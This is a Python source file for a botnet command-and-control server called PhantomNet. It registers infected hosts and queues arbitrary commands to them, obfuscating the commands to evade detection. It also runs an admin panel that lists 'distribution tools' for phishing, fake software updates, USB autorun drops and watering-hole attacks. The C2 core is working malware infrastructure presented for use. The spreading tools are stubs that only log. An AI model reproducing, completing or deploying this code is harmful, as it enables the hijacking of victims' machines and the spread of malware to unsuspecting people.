#!/usr/bin/env python3
"""
PhantomNet C2 Server - Streamlined Edition
Advanced command and control server with botnet management and admin panel
"""

import asyncio
import aiohttp.web
import sqlite3
import json
import base64
import hashlib
import hmac
import time
import random
import string
import ssl
import logging
import os
import sys
import threading
import queue
import subprocess
import tempfile
import shutil
import secrets
import requests
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Any
from dataclasses import dataclass, asdict
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
from flask import Flask, request, jsonify, render_template, redirect, url_for, session, flash, send_file
from flask_sqlalchemy import SQLAlchemy
from werkzeug.security import generate_password_hash, check_password_hash
import qrcode
from io import BytesIO

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('phantom.log'),
        logging.StreamHandler()
    ]
)

# Flask app setup
app = Flask(__name__)
app.secret_key = secrets.token_urlsafe(32)
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///phantom_c2.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False

db = SQLAlchemy(app)

# Database Models
class Admin(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80), unique=True, nullable=False)
    password_hash = db.Column(db.String(120), nullable=False)
    email = db.Column(db.String(120), unique=True, nullable=False)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    is_active = db.Column(db.Boolean, default=True)

class Bot(db.Model):
    id = db.Column(db.String(50), primary_key=True)
    ip_address = db.Column(db.String(45))
    hostname = db.Column(db.String(100))
    os_info = db.Column(db.String(100))
    username = db.Column(db.String(100))
    registered_at = db.Column(db.DateTime, default=datetime.utcnow)
    last_seen = db.Column(db.DateTime)
    status = db.Column(db.String(20), default='active')
    capabilities = db.Column(db.Text)  # JSON string
    encryption_key = db.Column(db.String(100))
    session_token = db.Column(db.String(100))

class Command(db.Model):
    id = db.Column(db.String(50), primary_key=True)
    bot_id = db.Column(db.String(50), db.ForeignKey('bot.id'), nullable=False)
    command = db.Column(db.Text, nullable=False)
    args = db.Column(db.Text)  # JSON string
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)
    status = db.Column(db.String(20), default='pending')
    result = db.Column(db.Text)

class DistributionTool(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    name = db.Column(db.String(100), nullable=False)
    description = db.Column(db.Text)
    tool_type = db.Column(db.String(50))  # email, social, file_sharing, etc.
    config = db.Column(db.Text)  # JSON string
    is_active = db.Column(db.Boolean, default=True)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

# Create database tables
with app.app_context():
    db.create_all()
    
    # Create default admin if not exists
    if not Admin.query.filter_by(username='admin').first():
        admin = Admin(
            username='admin',
            password_hash=generate_password_hash('phantom_admin_2024'),
            email='admin@phantomnet.com'
        )
        db.session.add(admin)
        db.session.commit()

    # Initialize default distribution tools
    default_tools = [
        {
            'name': 'Email Phishing Campaign',
            'description': 'Send phishing emails with embedded activation links',
            'tool_type': 'email',
            'config': json.dumps({
                'smtp_server': 'smtp.gmail.com',
                'smtp_port': 587,
                'use_tls': True,
                'templates': ['security_update', 'software_update', 'banking_alert']
            })
        },
        {
            'name': 'Social Media Distribution',
            'description': 'Spread activation links through social media platforms',
            'tool_type': 'social',
            'config': json.dumps({
                'platforms': ['twitter', 'facebook', 'linkedin'],
                'hashtags': ['#security', '#update', '#free', '#download']
            })
        },
        {
            'name': 'File Sharing Upload',
            'description': 'Upload fake software packages to file sharing platforms',
            'tool_type': 'file_sharing',
            'config': json.dumps({
                'platforms': ['mega', 'mediafire', 'dropbox', 'google_drive'],
                'software_names': ['Adobe_Flash_Update', 'Windows_Security_Patch', 'Antivirus_Pro']
            })
        },
        {
            'name': 'USB Drop Attack',
            'description': 'Create USB drives with autorun malware',
            'tool_type': 'physical',
            'config': json.dumps({
                'autorun_script': True,
                'fake_documents': True,
                'encryption': True
            })
        },
        {
            'name': 'Watering Hole Attack',
            'description': 'Compromise legitimate websites to distribute malware',
            'tool_type': 'web',
            'config': json.dumps({
                'injection_methods': ['javascript', 'iframe', 'redirect'],
                'target_sites': ['news', 'download', 'update']
            })
        }
    ]

    for tool_data in default_tools:
        if not DistributionTool.query.filter_by(name=tool_data['name']).first():
            tool = DistributionTool(**tool_data)
            db.session.add(tool)
    
    db.session.commit()

class PhantomC2Server:
    def __init__(self, host='0.0.0.0', port=8443, ssl_cert=None, ssl_key=None):
        self.host = host
        self.port = port
        self.ssl_cert = ssl_cert
        self.ssl_key = ssl_key
        self.bots: Dict[str, Bot] = {}
        self.commands: Dict[str, Command] = {}
        self.command_queue = queue.Queue()
        self.master_key = secrets.token_urlsafe(32)
        self.session_tokens = {}

    def generate_session_token(self, bot_id: str) -> str:
        """Generate secure session token for bot"""
        token = secrets.token_urlsafe(32)
        expires = datetime.now() + timedelta(hours=24)
        return token

    def verify_session_token(self, token: str) -> Optional[str]:
        """Verify session token and return bot_id if valid"""
        bot = Bot.query.filter_by(session_token=token).first()
        if bot and bot.last_seen and (datetime.now() - bot.last_seen).seconds < 86400:
            return bot.id
        return None

    def encrypt_data(self, data: str, key: str) -> str:
        """Encrypt data using AES-256-GCM"""
        key_bytes = hashlib.sha256(key.encode()).digest()
        iv = os.urandom(12)

        cipher = Cipher(algorithms.AES(key_bytes), modes.GCM(iv), backend=default_backend())
        encryptor = cipher.encryptor()

        ciphertext = encryptor.update(data.encode()) + encryptor.finalize()
        tag = encryptor.tag

        return base64.b64encode(iv + tag + ciphertext).decode()

    def decrypt_data(self, encrypted_data: str, key: str) -> str:
        """Decrypt data using AES-256-GCM"""
        key_bytes = hashlib.sha256(key.encode()).digest()
        data = base64.b64decode(encrypted_data)

        iv = data[:12]
        tag = data[12:28]
        ciphertext = data[28:]

        cipher = Cipher(algorithms.AES(key_bytes), modes.GCM(iv, tag), backend=default_backend())
        decryptor = cipher.decryptor()

        plaintext = decryptor.update(ciphertext) + decryptor.finalize()
        return plaintext.decode()

    def obfuscate_command(self, command: str) -> str:
        """Obfuscate command to avoid detection"""
        obfuscated = command
        obfuscated = base64.b64encode(obfuscated.encode()).decode()
        xor_key = random.randint(1, 255)
        obfuscated = ''.join(chr(ord(c) ^ xor_key) for c in obfuscated)
        obfuscated = chr(xor_key) + obfuscated
        obfuscated = obfuscated[::-1]
        obfuscated = base64.b64encode(obfuscated.encode()).decode()
        return obfuscated

    def deobfuscate_command(self, obfuscated: str) -> str:
        """Deobfuscate command"""
        data = base64.b64decode(obfuscated).decode()
        data = data[::-1]
        xor_key = ord(data[0])
        data = ''.join(chr(ord(c) ^ xor_key) for c in data[1:])
        command = base64.b64decode(data).decode()
        return command

    async def handle_bot_register(self, request):
        """Handle bot registration"""
        try:
            data = await request.json()
            bot_id = data['bot_id']
            bot_info = data['bot_info']

            # Create new bot instance
            bot = Bot(
                id=bot_id,
                ip_address=request.remote,
                hostname=bot_info.get('hostname', 'Unknown'),
                os_info=bot_info.get('os', 'Unknown'),
                username=bot_info.get('username', 'Unknown'),
                last_seen=datetime.now(),
                status='active',
                capabilities=json.dumps(bot_info.get('capabilities', [])),
                encryption_key=secrets.token_urlsafe(32),
                session_token=self.generate_session_token(bot_id)
            )

            # Save to database
            db.session.add(bot)
            db.session.commit()

            response_data = {
                'session_token': bot.session_token,
                'encryption_key': bot.encryption_key,
                'status': 'registered'
            }

            return aiohttp.web.json_response(response_data)

        except Exception as e:
            logging.error(f"Bot registration error: {e}")
            return aiohttp.web.Response(status=500)

    async def handle_bot_heartbeat(self, request):
        """Handle bot heartbeat with command retrieval"""
        try:
            data = await request.json()
            session_token = data.get('session_token')

            bot_id = self.verify_session_token(session_token)
            if not bot_id:
                return aiohttp.web.Response(status=401)

            # Update bot status
            bot = Bot.query.get(bot_id)
            if bot:
                bot.last_seen = datetime.now()
                bot.status = 'active'
                db.session.commit()

            # Get pending commands
            commands = Command.query.filter_by(bot_id=bot_id, status='pending').all()

            # Obfuscate commands
            obfuscated_commands = []
            for cmd in commands:
                obfuscated_cmd = {
                    'id': cmd.id,
                    'command': self.obfuscate_command(cmd.command),
                    'args': [self.obfuscate_command(arg) for arg in json.loads(cmd.args or '[]')]
                }
                obfuscated_commands.append(obfuscated_cmd)

            response_data = {
                'commands': obfuscated_commands,
                'status': 'active'
            }

            return aiohttp.web.json_response(response_data)

        except Exception as e:
            logging.error(f"Heartbeat error: {e}")
            return aiohttp.web.Response(status=500)

    async def handle_command_result(self, request):
        """Handle command execution results"""
        try:
            data = await request.json()
            session_token = data.get('session_token')

            bot_id = self.verify_session_token(session_token)
            if not bot_id:
                return aiohttp.web.Response(status=401)

            command_id = data.get('command_id')
            result = data.get('result')
            status = data.get('status', 'completed')

            # Update command in database
            cmd = Command.query.get(command_id)
            if cmd:
                cmd.result = result
                cmd.status = status
                db.session.commit()

            return aiohttp.web.json_response({'status': 'received'})

        except Exception as e:
            logging.error(f"Command result error: {e}")
            return aiohttp.web.Response(status=500)

    def add_command(self, bot_id: str, command: str, args: List[str] = None) -> str:
        """Add new command to bot"""
        if args is None:
            args = []

        command_id = secrets.token_urlsafe(16)
        cmd = Command(
            id=command_id,
            bot_id=bot_id,
            command=command,
            args=json.dumps(args),
            timestamp=datetime.now(),
            status='pending',
            result=None
        )

        db.session.add(cmd)
        db.session.commit()

        return command_id

    async def start_server(self):
        """Start the C2 server"""
        app_web = aiohttp.web.Application()

        # Add routes
        app_web.router.add_post('/register', self.handle_bot_register)
        app_web.router.add_post('/heartbeat', self.handle_bot_heartbeat)
        app_web.router.add_post('/result', self.handle_command_result)

        # Create SSL context if certificates provided
        ssl_context = None
        if self.ssl_cert and self.ssl_key:
            ssl_context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
            ssl_context.load_cert_chain(self.ssl_cert, self.ssl_key)

        runner = aiohttp.web.AppRunner(app_web)
        await runner.setup()

        site = aiohttp.web.TCPSite(
            runner, self.host, self.port, ssl_context=ssl_context
        )

        logging.info(f"PhantomNet C2 Server starting on {self.host}:{self.port}")
        await site.start()

        # Keep server running
        while True:
            await asyncio.sleep(1)

# Flask routes for admin panel
@app.route('/admin/login', methods=['GET', 'POST'])
def admin_login():
    """Admin login page"""
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')

        admin = Admin.query.filter_by(username=username).first()

        if admin and check_password_hash(admin.password_hash, password):
            session['admin_id'] = admin.id
            session['admin_username'] = admin.username
            return redirect(url_for('admin_dashboard'))
        else:
            flash('Invalid credentials', 'error')

    return render_template('admin/login.html')

@app.route('/admin/dashboard')
def admin_dashboard():
    """Admin dashboard"""
    if 'admin_id' not in session:
        return redirect(url_for('admin_login'))

    # Get statistics
    total_bots = Bot.query.count()
    active_bots = Bot.query.filter_by(status='active').count()
    total_commands = Command.query.count()
    pending_commands = Command.query.filter_by(status='pending').count()

    # Get recent activity
    recent_bots = Bot.query.order_by(Bot.last_seen.desc()).limit(10).all()
    recent_commands = Command.query.order_by(Command.timestamp.desc()).limit(10).all()

    return render_template('admin/dashboard_new.html',
                         total_bots=total_bots,
                         active_bots=active_bots,
                         total_commands=total_commands,
                         pending_commands=pending_commands,
                         recent_bots=recent_bots,
                         recent_commands=recent_commands)

@app.route('/admin/bots')
def admin_bots():
    """Manage bots"""
    if 'admin_id' not in session:
        return redirect(url_for('admin_login'))

    bots = Bot.query.order_by(Bot.last_seen.desc()).all()
    return render_template('admin/bots.html', bots=bots)

@app.route('/admin/bots/<bot_id>/command', methods=['POST'])
def admin_send_command(bot_id):
    """Send command to bot"""
    if 'admin_id' not in session:
        return redirect(url_for('admin_login'))

    command = request.form.get('command')
    args = request.form.get('args', '').split()

    if command:
        server = PhantomC2Server()
        server.add_command(bot_id, command, args)
        flash(f'Command sent to bot {bot_id}', 'success')

    return redirect(url_for('admin_bots'))

@app.route('/admin/distribution')
def admin_distribution():
    """Distribution tools management"""
    if 'admin_id' not in session:
        return redirect(url_for('admin_login'))

    tools = DistributionTool.query.all()
    return render_template('admin/distribution.html', tools=tools)

@app.route('/admin/distribution/<int:tool_id>/run', methods=['POST'])
def admin_run_distribution_tool(tool_id):
    """Run distribution tool"""
    if 'admin_id' not in session:
        return redirect(url_for('admin_login'))

    tool = DistributionTool.query.get_or_404(tool_id)
    config = json.loads(tool.config)
    
    # Here you would implement the actual distribution logic
    # For now, just log the action
    logging.info(f"Running distribution tool: {tool.name}")
    flash(f'Distribution tool {tool.name} executed', 'success')

    return redirect(url_for('admin_distribution'))

@app.route('/admin/logout')
def admin_logout():
    """Admin logout"""
    session.clear()
    return redirect(url_for('admin_login'))

async def main():
    """Main entry point"""
    server = PhantomC2Server(
        host='0.0.0.0',
        port=8443,
        ssl_cert='cert.pem',
        ssl_key='key.pem'
    )

    # Start Flask admin panel in a separate thread
    def run_flask():
        app.run(host='0.0.0.0', port=5000, debug=False, use_reloader=False)
    
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()

    # Start C2 server
    await server.start_server()

if __name__ == '__main__':
    asyncio.run(main())
